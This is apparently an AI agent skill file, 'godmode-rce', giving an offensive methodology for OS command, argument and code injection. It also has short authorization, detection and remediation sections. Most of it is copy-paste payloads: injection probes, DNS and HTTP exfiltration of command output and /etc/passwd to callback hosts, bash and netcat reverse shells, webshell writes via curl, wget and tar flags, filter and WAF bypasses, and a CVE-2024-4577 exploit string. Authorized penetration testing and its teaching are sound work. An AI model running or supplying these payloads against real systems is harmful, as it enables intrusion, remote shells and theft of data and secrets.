---
name: godmode-rce
description: "Remote code / command execution for authorized web and API testing: detect and exploit OS command injection (in-band, blind, time-based), argument/option injection (CWE-88), and code injection in eval-family sinks (PHP, Python, Node, Ruby, Java, Perl). Covers input-to-shell discovery, separator/metacharacter payloads, blind confirmation via timing and OAST, filter/WAF bypass (quoting, variable expansion, IFS, wildcards, base64/encoding), argument-injection flag abuse when separators are filtered, deserialization and SSTI/SQLi→RCE chaining, and safe reverse-shell/PoC handling. Load when user input may reach a shell, interpreter, or dangerous API — ping/host/convert/export features, file processors, webhooks, or when chaining another bug (SQLi/SSTI/SSRF/XXE/upload) to code execution."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API / Host OS"
severity: critical
difficulty: advanced
triggers:
  - "rce"
  - "remote code execution"
  - "command injection"
  - "os command injection"
  - "code injection"
  - "argument injection"
  - "eval injection"
  - "blind command injection"
  - "reverse shell"
  - "chain to rce"
tags:
  - injection
  - web
  - rce
  - owasp-top-10
mitre:
  - T1190
  - T1059
  - T1059.004
cwe:
  - CWE-78
  - CWE-77
  - CWE-88
  - CWE-94
owasp:
  - "A03:2021"
  - "WSTG-INPV-12"
capec:
  - CAPEC-248
  - CAPEC-88
tools:
  - burp-suite
  - interactsh
  - commix
  - netcat
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-ssti
  - godmode-sqli
  - godmode-ssrf
  - godmode-xxe
  - godmode-waf-bypass
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — OS command injection"
    url: "https://portswigger.net/web-security/os-command-injection"
    kind: docs
  - title: "OWASP WSTG — Testing for Command Injection (WSTG-INPV-12)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/12-Testing_for_Command_Injection"
    kind: standard
  - title: "OWASP — Command Injection Defense Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html"
    kind: standard
  - title: "PayloadsAllTheThings — Command Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection"
    kind: research
  - title: "PayloadsAllTheThings — Argument Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Argument%20Injection"
    kind: research
  - title: "YesWeHack — The ultimate guide to OS command injection"
    url: "https://www.yeswehack.com/learn-bug-bounty/ultimate-guide-os-command-injection"
    date: "2024"
    kind: blog
  - title: "Fastly — Back to basics: OS command injection"
    url: "https://www.fastly.com/blog/back-to-basics-os-command-injection"
    kind: blog
  - title: "commix — automated command-injection exploitation tool"
    url: "https://github.com/commixproject/commix"
    kind: tool
  - title: "GTFOBins — Unix binaries for shell/command escape"
    url: "https://gtfobins.github.io/"
    kind: tool
  - title: "HackTricks — Command Injection"
    url: "https://book.hacktricks.xyz/pentesting-web/command-injection"
    kind: research
  - title: "DEVCORE — CVE-2024-4577: PHP-CGI argument injection RCE (Best-Fit encoding)"
    url: "https://devco.re/blog/2024/06/06/security-alert-cve-2024-4577-php-cgi-argument-injection-vulnerability-en/"
    date: "2024-06"
    kind: advisory
  - title: "NVD — CVE-2024-4577 (PHP-CGI argument injection)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-4577"
    date: "2024-06"
    kind: cve
  - title: "Sonar — argument-injection-vectors (curated exploitable-option list)"
    url: "https://sonarsource.github.io/argument-injection-vectors/"
    kind: research
  - title: "Sonar — Securing Developer Tools: Unpatched Code Vulnerabilities in Gogs (CVE-2024-39930/39932, argument injection)"
    url: "https://www.sonarsource.com/blog/securing-developer-tools-unpatched-code-vulnerabilities-in-gogs-1/"
    date: "2024-07"
    kind: research
---

# Remote Code / Command Execution — Offensive Testing Methodology

RCE is the top of the impact ladder: arbitrary commands or code on the server. It arrives two ways — **directly**, when user input reaches a shell (`system`/`exec`/backticks) or a dangerous interpreter sink (`eval`/`pickle`/`Function`), or **as a chain**, when another bug (SQLi, SSTI, SSRF→Redis, XXE, insecure upload, deserialization) is escalated to execution. Most modern RCE is **blind** — no command output in the response — so timing and OAST confirmation, plus filter bypass, are the core skills.

> **Authorization:** RCE is maximally sensitive. Only test inputs in a written, authorized scope. Confirm with benign commands (`id`, a DNS/HTTP callback, a timestamped canary file); treat reverse shells, persistence, and any host modification as destructive — get explicit approval, log every command, and clean up. Never run wipers/ransomware-style payloads. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find input→exec sinks:** features that shell out (ping/traceroute/nslookup, DNS/host lookups, image/PDF convert, archive/zip, backup/export, git/SVN ops, "run"/"test" buttons) or interpreter sinks (template/formula eval, serialized objects, dynamic code).
2. **Confirm safely:** in-band separator test → if no output, **time-based** → if timing is unreliable, **OAST** (DNS/HTTP callback).
3. **Identify OS/shell** (Unix vs Windows; `sh`/`bash`/`cmd`/`powershell`) and the execution context (user, container).
4. **Beat filters:** separators, quoting, `$IFS`, variable expansion, wildcards, encoding; pivot to **argument injection** when separators are blocked.
5. **Escalate** only within scope: read a file, prove exec, then (if authorized) upgrade to an interactive shell.
6. **Prove impact safely** and report with parameterization/allowlist remediation.

---

## Reconnaissance & Surface Mapping

```text
# High-value "shells out" features
host/ping/traceroute/nslookup/whois tools        file convert (ImageMagick/ffmpeg/libreoffice)
PDF/thumbnail generation      backup/export/import     archive (zip/tar/unzip) with filenames
git/svn/package operations    "test connection" (sends host/cmd to a CLI)    cron/webhook runners
# Interpreter sinks (code injection, not shell)
eval()/exec() (PHP/Python/Ruby/Perl), Function()/vm (Node), Ognl/SpEL/EL (Java),
Marshal/pickle/unserialize/ObjectInputStream (deserialization -> see chaining)
```

Note the parameter and whether input is passed to a shell string (`sh -c "... $input"`) or to an exec array (`execve(cmd, [args])`) — the latter blocks separators but may allow **argument injection**.

---

## Detection & Triage

### In-band separator probe

```bash
# append a command with each separator; look for the extra output
; id            | id            || id           && id
`id`            $(id)          %0a id          # newline (URL-encoded)
# Windows
& whoami        | whoami        && whoami
```

Decision tree:

- Extra command **output appears in the response** → **in-band command injection**; enumerate.
- No output, but the **response time changes** with a sleep → **blind, time-based**.
- No output and no timing shift, but an **OAST callback fires** → **blind, OOB**.
- Only certain separators work → map the filter (which chars pass) before crafting.
- Input goes to an **exec array** (separators inert) → test **argument injection** (flags), not separators.

### Time-based confirmation (blind)

```bash
# Unix
& sleep 10 &            ; sleep 10 ;            `sleep 10`            $(sleep 10)
| ping -c 10 127.0.0.1 |
# Windows
& ping -n 10 127.0.0.1 &
```

Repeat against a 0s baseline to rule out jitter. Caveat: if the app returns the HTTP response *before* the spawned command completes, timing won't register — use OAST instead.

### OAST confirmation (blind, most reliable)

```bash
# Unix — DNS beacon (works even when only DNS egress exists)
& nslookup <id>.oast.site &        ; curl http://<id>.oast.site ;
`nslookup $(whoami).<id>.oast.site`     # exfil whoami into the subdomain
# Windows
& nslookup <id>.oast.site &
```

A unique subdomain per payload attributes the callback to the exact field; embedding command output in the subdomain (`$(whoami).<id>...`) proves execution *and* leaks the result over DNS.

---

## Exploitation

### Enumerate (once execution is confirmed)

```bash
id; uname -a; hostname; whoami; pwd        # Unix context
cat /etc/passwd; ls -la /; env             # files + environment (secrets often in env)
# Windows
whoami; hostname; systeminfo; type C:\Windows\win.ini
```

### Blind output exfiltration

```bash
# over DNS (chunk/encode as needed)
& nslookup `whoami`.<id>.oast.site &
& for i in $(cat /etc/passwd | base64 -w0 | fold -w60); do nslookup $i.<id>.oast.site; done &
# over HTTP
& curl http://<id>.oast.site/?d=$(id | base64 -w0) &
# write output to a web-readable path you can then fetch
& id > /var/www/html/gm-<id>.txt &
```

### Code injection (interpreter sinks)

```php
// PHP eval context
system('id'); //      '.system('id').'      ${system('id')}
```
```python
# Python eval/exec context
__import__('os').system('id')
# os.popen read for output
__import__('os').popen('id').read()
```
```javascript
// Node Function/vm/eval context
require('child_process').execSync('id').toString()
global.process.mainModule.require('child_process').execSync('id')
```
```ruby
# Ruby
`id`    system('id')    eval("`id`")
```

For deserialization (pickle/unserialize/ObjectInputStream/Marshal) and SSTI code sinks, see the chaining section — those have their own primitives.

### Reverse / bind shell (gated — destructive, authorize first)

```bash
# Prefer upgrading only with approval. Examples (Unix):
bash -i >& /dev/tcp/<your-ip>/4444 0>&1
# mkfifo variant for restricted shells
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <your-ip> 4444 >/tmp/f
# then upgrade TTY: python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Use GTFOBins for turning allowed binaries into shells/file-read/privesc when the app runs a restricted command set.

---

## Argument / Option Injection (when separators are filtered)

If input is passed as an argument to a fixed binary (exec array; no shell), you can't add a new command — but you can inject **flags** that change the existing program's behaviour (CWE-88). This is the modern bypass when `;|&` are blocked and `escapeshellarg`-style quoting is in place.

```text
# generic: inputs starting with - / -- are treated as options
# curl: write/read arbitrary files, SSRF
-o /var/www/html/shell.php   --upload-file /etc/passwd   -K /path/to/config
# tar: run a program via checkpoint action
--checkpoint=1 --checkpoint-action=exec=sh\ shell.sh
# git: core.fsmonitor / ext:: / upload-pack to run commands
-c core.fsmonitor=id   ext::sh -c id
# wget: output to arbitrary path (filter-bypass style, cf. CVE-2024-0815)
-O /var/www/html/x.php
# zip/7z/rsync/find/ssh (-o ProxyCommand) all have exec-capable flags — see GTFOBins
ssh -o ProxyCommand='id;false' x@y
find . -exec id \;
```

Decision point: does the sink prepend `--` (end-of-options)? If not, a leading-dash value is interpreted as an option. Test with a harmless flag first (`--version`/`--help`) to confirm flag parsing before weaponizing.

---

## Chaining Other Bugs to RCE

```text
SQLi      -> MSSQL xp_cmdshell / PostgreSQL COPY..TO PROGRAM / MySQL INTO OUTFILE webshell  (godmode-sqli)
SSTI      -> engine RCE gadget (Jinja2/Freemarker/Twig)                                     (godmode-ssti)
SSRF      -> gopher://Redis write webshell / internal unauth admin                          (godmode-ssrf)
XXE       -> php://expect, jar:, or file-write chains (parser/stack dependent)              (godmode-xxe)
Upload    -> drop .php/.jsp/.aspx webshell or poison a processed file (ImageMagick/ffmpeg)
Deserial. -> gadget chain (ysoserial Java, phpggc PHP, pickle Python) -> exec
```

Deserialization is often the highest-yield chain: identify the format (Java serialized `AC ED 00 05` / base64 `rO0`, PHP `O:`, Python pickle), then generate a gadget with `ysoserial`/`phpggc`. Gate execution behind approval.

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify numbers/versions against NVD or the vendor before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-06 | **CVE-2024-4577 — PHP-CGI argument injection → RCE** | PHP-CGI on **Windows** (Apache + PHP-CGI, XAMPP default); fixed 8.1.29 / 8.2.20 / 8.3.8 | Patch-bypass of CVE-2012-1823 via Windows **Best-Fit** encoding: a soft-hyphen (`%AD`) is folded to `-`, injecting `php.ini`-overriding flags (`-d allow_url_include=1 -d auto_prepend_file=php://input`) → run POST-body PHP. CVSS ~9.8, actively exploited — DEVCORE (Orange Tsai) / NVD |
| 2024-07 | **CVE-2024-39930 / CVE-2024-39932 — argument injection → RCE** | Gogs built-in SSH server; changes-preview feature | CVSS 9.9; inject `--` flags into the invoked binary; mirrors the Git/Mercurial `--upload-pack`/`--config` class — Sonar |
| 2025 | **CVE-2025-43730 — argument injection (CWE-88)** | Dell ThinOS 10 < 2508_10.0127 | Improper neutralization of argument delimiters → OS command exec — NVD |
| 2025 | **CVE-2025-44880 — pre-auth OS command injection** | DrayTek VigorSwitch (CGI endpoint) | Unauthenticated RCE via a CGI parameter reaching a shell — NVD |
| 2024 | **CVE-2024-0815 — command injection via download helper (filter bypass)** | PaddlePaddle `paddle.utils.download._wget_download` 2.6.0 | Filter on the URL/args bypassed to inject into `wget` — NVD |
| 2025 | **CVE-2025-47901 — blind OS command injection** | Microchip Time Provider 4100 | Authenticated input reaches a shell; no output (blind) — NVD |
| ongoing | **Argument injection (CWE-88) as separator-filter bypass** | apps using exec arrays + `curl`/`git`/`tar`/`wget`/`rsync`/`ssh` | Inject `-`/`--` flags to repurpose the invoked binary — Sonar argument-injection-vectors / PayloadsAllTheThings / OWASP |
| ongoing | **`child_process` `shell:true` allowlist bypass** | Node.js apps that allowlist the command name but join args with `shell:true` | Shell metacharacters survive in the argument string → classic injection despite the allowlist — GHSA/Snyk |
| ongoing | **Deserialization → RCE gadget chains** | Java (ysoserial), PHP (phpggc), Python pickle | Primary modern RCE route in many stacks — `godmode-deserialization` |
| ongoing | **SSTI / SQLi / SSRF→Redis chains to RCE** | template engines, MSSQL/PgSQL, internal Redis | See the related godmode skills — PortSwigger / research |

Never invent CVE numbers; if unsure, cite the technique and the advisory.

---

## Payload Arsenal

The payloads above cover the common path. The **full, copy-paste arsenal** — all separator/metacharacter variants (Unix + Windows + PowerShell), blind time/OAST confirmations, per-language code-injection sinks (PHP, Python, Node, Ruby, Perl, Java EL/OGNL/SpEL), the **argument-injection flag catalogue** (`curl`/`wget`/`git`/`tar`/`rsync`/`ssh`/`zip`/`find`/`ffmpeg`/`gcc`/`java`), CVE-2024-4577-style PHP-CGI flag injection, GTFOBins escapes, and safe reverse-shell/upgrade snippets — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it for the exhaustive per-sink set.

High-signal selection:

```bash
# Unix separators / substitution (append to a shelled-out value)
;id    |id    ||id    &&id    `id`    $(id)    %0aid    %0d%0aid    $(printf id)
# blind confirm: timing, then OAST (DNS even when only DNS egress)
;sleep 10;    &nslookup $(whoami).<id>.oast.site&    ;curl http://<id>.oast.site/$(id|base64)|
# argument injection when separators are filtered (value starts with -)
curl:  -o/var/www/html/s.php http://<id>/s   | tar: --checkpoint=1 --checkpoint-action=exec=id
git:   -c core.fsmonitor=id   | wget: -O/var/www/html/x.php http://<id>/x  | ssh: -oProxyCommand=id
# PHP-CGI Best-Fit flag injection (CVE-2024-4577, Windows) — query string
?%ADd+allow_url_include%3D1+%ADd+auto_prepend_file%3Dphp://input   (POST body = <?php system('whoami');?>)
```
```python
__import__('os').popen('id').read()                 # Python eval/exec
```
```javascript
require('child_process').execSync('id').toString()  # Node Function/vm
```

## WAF / Filter / Defense Bypass

Each bypass is tied to the defense it defeats; the **full Bypass Playbook** — whitespace/`$IFS`, separator swaps, keyword splitting/quoting/globbing, base64/hex/env-var reconstruction, Windows `^`/substring, PowerShell encoding, and the argument-injection pivot with its flag catalogue — is in [`bypasses.md`](bypasses.md).

```bash
# blocked spaces -> ${IFS} / tab / brace expansion
cat${IFS}/etc/passwd        {cat,/etc/passwd}        cat$IFS$9/etc/passwd
# blocked separators -> newline / %0a, or background &
%0aid       %0a%0did
# keyword filters -> quoting / concatenation / globbing splits the word
c''at /etc/pas''swd         c\at /e\tc/pa\sswd        /???/c?t /etc/pa??wd   (wildcards)
w"h"o"a"mi                  $(printf 'id')            $(echo aWQ=|base64 -d)   (base64 the command)
# variable slicing (bash)
a=/etc/passwd; cat $a       ${PATH:0:1} -> "/"
# Windows: caret / quotes / env-var substring
who^ami       w"h"oami      %HOMEPATH:~0,1%
```

Match the bypass to the exact filter and shell observed. When separators are truly gone, switch to **argument injection** (above). Cross-surface WAF evasion lives in `godmode-waf-bypass`.

---

## Proving Impact (Safe PoC)

- Confirm with **`id`/`whoami`/`hostname`** or a **DNS/HTTP callback** — never a destructive command.
- Prove **arbitrary read** with a benign file (`/etc/hostname`, `/etc/passwd`, or a planted canary), not credentials/keys.
- Prove **write/exec** by creating a **timestamped canary** (`/tmp/gm-<id>-$(date +%s)`) rather than modifying app/system files.
- Capture: the request, the payload, the command output (or callback log), and the execution context (OS user/container). RCE = critical; this is enough for the report.
- Treat **reverse shells, persistence, lateral movement, and privilege escalation** as separate, explicitly-authorized phases — don't do them "to prove it."

## Detection / Defender View

- **In logs:** shell metacharacters (`;`, `|`, `&`, backticks, `$(`, `%0a`), `IFS`, leading `-`/`--` option values, `sleep`/`ping -c`, `nslookup`/`curl` to unfamiliar domains in request params; web/app process spawning `sh -c`, `cmd /c`, `powershell`, `nslookup`, `curl`, `nc`, `bash -i`.
- **Signatures/queries:** EDR on the web/app user spawning shells or network tools (highest-signal RCE detection); CRS command-injection rules; egress monitoring for DNS/HTTP beacons from app hosts; alert on new files in web roots (`*.php`/`*.jsp`/`*.aspx`).
- **Hunt:** unexpected child processes of the web server, outbound connections to raw IPs/ports (reverse shells), base64-decoded command patterns, argument-injection flags (`--checkpoint-action`, `-o ProxyCommand`, `core.fsmonitor`) in process args; deserialization markers (`rO0`, `AC ED 00 05`) in inputs.

## Remediation

- **Don't call the shell with user input.** Use parameterized/array exec APIs that pass args directly to the binary (`execve`-style: `subprocess.run([...], shell=False)`, `ProcessBuilder(list)`, `child_process.execFile`), never `system`/`sh -c "..."` with concatenation.
- **Prefer native libraries over shelling out** (e.g. a DNS library instead of invoking `nslookup`).
- **Allowlist** the exact operation/arguments; validate against a strict pattern; **prepend `--`** (end-of-options) to block argument injection, and reject values beginning with `-`.
- **Avoid dangerous interpreter sinks** (`eval`/`pickle`/`unserialize`/`ObjectInputStream`); if deserialization is required, use safe formats (JSON) or strict allowlists/look-ahead filters.
- **Least privilege + containment:** run the app as an unprivileged user, in a container/jail with no outbound egress and a read-only filesystem where possible, so even successful RCE is contained.
- Patch stacks promptly and audit every "run a tool" feature.

## Engagement Cheatsheet

```bash
# 1. probe
; id    | id    && id    `id`    $(id)    %0aid         (Windows: & whoami &)
# 2. blind
time: & sleep 10 &      oast: & nslookup `whoami`.<id>.oast.site &
# 3. bypass filters
cat${IFS}/etc/passwd    {cat,/etc/passwd}    c''at /etc/pas''swd    $(echo aWQ=|base64 -d)
# 4. no separators? argument injection
curl -o /var/www/html/x.php ...     tar --checkpoint-action=exec=sh ...   (test --help first)
# 5. automate
commix --url='https://target/?host=FUZZ' --level=2
# 6. prove with id/callback/canary, treat shells as a separate authorized phase, report param/allowlist fix
```

## Pitfalls & OPSEC

- Time-based tests false-positive on jittery networks and **fail entirely** if the app responds before the command finishes — cross-check with OAST.
- In-band output may be truncated/encoded by the app — if a command "does nothing," confirm via DNS/HTTP callback before dismissing.
- Exec-array sinks make separators inert; don't conclude "not vulnerable" without testing **argument injection**.
- Reverse shells, outbound connections, and new web-root files are **loud** and may trip EDR/IR — only with approval, and announce/clean up per ROE.
- Mind the OS/shell: `;`/`$IFS`/backticks are Unix; Windows wants `&`/`^`/`%VAR%` — a payload that fails may just be the wrong shell.
- Base64/encoded payloads need the right decoder present (`base64 -d` vs `-D` on macOS) and a shell to run them.
- Chained RCE (deserialization/SSTI/SQLi) often runs as a different/more-privileged service account — note the context; don't assume webserver user.

## Key References

- CWE-78 (OS command injection), CWE-77 (command injection), CWE-88 (argument injection), CWE-94 (code injection); OWASP A03:2021; WSTG-INPV-12; CAPEC-248 / CAPEC-88; ATT&CK T1190, T1059 / T1059.004.
- PortSwigger Web Security Academy — OS command injection — https://portswigger.net/web-security/os-command-injection
- OWASP WSTG — Testing for Command Injection; OWASP Command Injection Defense Cheat Sheet — https://owasp.org
- PayloadsAllTheThings — Command Injection and Argument Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- commix — automated exploitation — https://github.com/commixproject/commix
- GTFOBins — binary-to-shell escapes — https://gtfobins.github.io/
- CVEs — CVE-2024-4577 (PHP-CGI argument injection RCE), CVE-2024-39930/39932 (Gogs argument injection), CVE-2024-0815 (filter-bypass cmd injection), CVE-2025-47901 (blind cmd injection), CVE-2025-43730 (Dell ThinOS arg injection), CVE-2025-44880 (DrayTek pre-auth RCE) — see NVD / vendor advisories
- DEVCORE — CVE-2024-4577 PHP-CGI argument injection — https://devco.re/blog/2024/06/06/security-alert-cve-2024-4577-php-cgi-argument-injection-vulnerability-en/
- Sonar — argument-injection-vectors (exploitable-option catalogue) — https://sonarsource.github.io/argument-injection-vectors/
- HackTricks — Command Injection — https://book.hacktricks.xyz/pentesting-web/command-injection
- Companion files in this folder: [`arsenal.md`](arsenal.md), [`bypasses.md`](bypasses.md)
